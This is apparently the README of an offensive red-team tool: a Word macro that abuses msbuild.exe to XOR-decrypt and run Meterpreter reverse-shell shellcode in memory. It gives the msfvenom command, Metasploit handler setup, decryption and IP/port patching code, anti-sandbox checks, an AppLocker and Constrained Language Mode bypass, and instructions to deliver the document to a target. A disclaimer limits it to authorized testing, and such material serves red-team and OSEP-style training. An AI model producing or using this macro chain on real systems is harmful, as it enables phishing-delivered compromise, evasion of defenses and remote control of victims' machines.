# MSBuild Macro Runner

A VBA macro that leverages MSBuild's `CodeTaskFactory` to execute XOR-encrypted Meterpreter shellcode in memory. Designed for red team engagements and OSEP-style environments where AppLocker restricts direct executable and PowerShell execution.

## Disclaimer

**This tool is intended for authorized security testing and educational purposes only. You must have explicit written permission before using it against any system. Unauthorized access to computer systems is illegal.**

## How It Works

1. VBA macro (`AutoOpen`) triggers when the Word document is opened
2. Writes a `.csproj` MSBuild project file to `%TEMP%` with a randomized filename
3. Executes it via `msbuild.exe` (a Microsoft-signed LOLBin whitelisted by AppLocker default rules)
4. MSBuild's `CodeTaskFactory` compiles and runs inline C# that:
   - Performs anti-sandbox checks (Sleep timing + VirtualAllocExNuma)
   - XOR-decrypts the embedded shellcode with a multi-byte key
   - Patches the callback IP/port at runtime (no shellcode regeneration needed)
   - Allocates RWX memory, copies shellcode, and executes via `CreateThread`

## Features

- **AppLocker bypass** — `msbuild.exe` is a trusted, signed .NET binary
- **CLM irrelevant** — no PowerShell involved; pure compiled C# execution
- **Multi-byte XOR encryption** — shellcode encrypted with repeating key via msfvenom `--encrypt xor`
- **Runtime IP/port patching** — change two variables for each engagement, no shellcode rebuild
- **Anti-sandbox** — Sleep acceleration detection + NUMA allocation probe
- **Randomized temp files** — avoids static filename-based IOC detection
- **Architecture-aware** — selects Framework vs Framework64 based on Office bitness

## Setup (One-Time)

Generate XOR-encrypted shellcode with placeholder callback values:

```bash
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=17.17.17.17 LPORT=8738 EXITFUNC=thread \
  --encrypt xor --encrypt-key 'OsEp2026!' \
  -f csharp
```

Paste the output byte array into the `ts.Write` lines inside `WriteCsproj` in `msbuild.vba`.

The placeholder IP `17.17.17.17` and port `8738` (0x2222) are embedded in the encrypted blob. They get patched at runtime after decryption — so you never need to regenerate.

## Usage (Per Engagement)

**1.** Edit the two variables at the top of `AutoOpen` in `msbuild.vba`:

```vbnet
targetIP = "192.168.1.100"
targetPort = 443
```

**2.** Start the matching listener:

```bash
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 443
set ExitOnSession false
exploit -j
```

**3.** Embed the macro into a Word document (`.doc` — Word 97-2003 format), deliver to target.

## Technical Details

### Shellcode Encoding

The shellcode is encrypted using multi-byte XOR with a 9-character key. At runtime:

```csharp
byte[] keyBytes = Encoding.ASCII.GetBytes(xorKey);
byte[] buf = new byte[enc.Length];
for (int i = 0; i < buf.Length; i++)
    buf[i] = (byte)(enc[i] ^ keyBytes[i % keyBytes.Length]);
```

### VBA Line-Length Workaround

VBA enforces a ~1024 character limit per logical line. The shellcode byte array exceeds this when written as hex literals, so it's split across multiple `ts.Write` calls (not `ts.WriteLine`). Each `ts.Write` appends to the same line in the output `.csproj` without inserting newlines — the result is a single valid C# array declaration:

```vbnet
ts.Write "        byte[] enc = {"
ts.Write "0xb3,0x9b,0xca,..."    ' chunk 1
ts.Write "0x6d,0x5a,0x05,..."    ' chunk 2
ts.Write "0x32,0x4b,0x09,...};"  ' chunk 3 (closing brace)
```

This produces one unbroken line in the `.csproj` that the C# compiler sees as a normal array initializer.

### Runtime IP/Port Patching

After XOR decryption, the C# task searches the raw shellcode for the `sockaddr_in` placeholder:

```csharp
byte[] pattern = { 0x02, 0x00, 0x22, 0x22 }; // AF_INET + port 8738
```

Offsets for x86 `reverse_tcp`:
- Port: `pos + 2` (big-endian)
- IP: `pos - 5` (pushed via separate instruction before sockaddr)

### Anti-Sandbox

| Check | Technique | Rationale |
|-------|-----------|-----------|
| Sleep timing | `Sleep(5000)` then compare `DateTime.Now` delta | Sandboxes accelerate sleep; if < 4.5s elapsed, exit |
| NUMA alloc | `VirtualAllocExNuma` on node 0 | Most emulators lack NUMA topology; returns null in sandbox |

### MSBuild Execution

```xml
<UsingTask TaskName="MetTcp" TaskFactory="CodeTaskFactory"
  AssemblyFile="C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
  <Task>
    <Code Type="Class" Language="cs"><![CDATA[ ... ]]></Code>
  </Task>
</UsingTask>
```

`CodeTaskFactory` compiles inline C# at build time. The compiled code has full access to `DllImport`, `Marshal`, and Win32 APIs — equivalent to a standalone C# executable but executed through a trusted binary.

## Why This Approach

| Alternative | Problem |
|-------------|---------|
| Direct PowerShell | Blocked by Constrained Language Mode (CLM) |
| Standalone .exe | Blocked by AppLocker executable rules |
| `Add-Type` in PS | Blocked by CLM (can't access .NET types) |
| `msbuild.exe` inline task | Trusted binary, compiles C# at runtime, bypasses both |

## Limitations

- Defender behavioral detection may flag `VirtualAlloc(RWX)` + `CreateThread` pattern
- Session lives in `msbuild.exe` process — use `AutoRunScript post/windows/manage/migrate` on the handler for stability
- x86 payload only in current form (x64 requires different IP offset: `pos + 4` instead of `pos - 5`)

## References

- [MSBuild Inline Tasks — Microsoft Docs](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-inline-tasks)
- [LOLBAS — msbuild.exe](https://lolbas-project.github.io/lolbas/Binaries/Msbuild/)
- [MITRE ATT&CK T1127.001](https://attack.mitre.org/techniques/T1127/001/)

## License

MIT
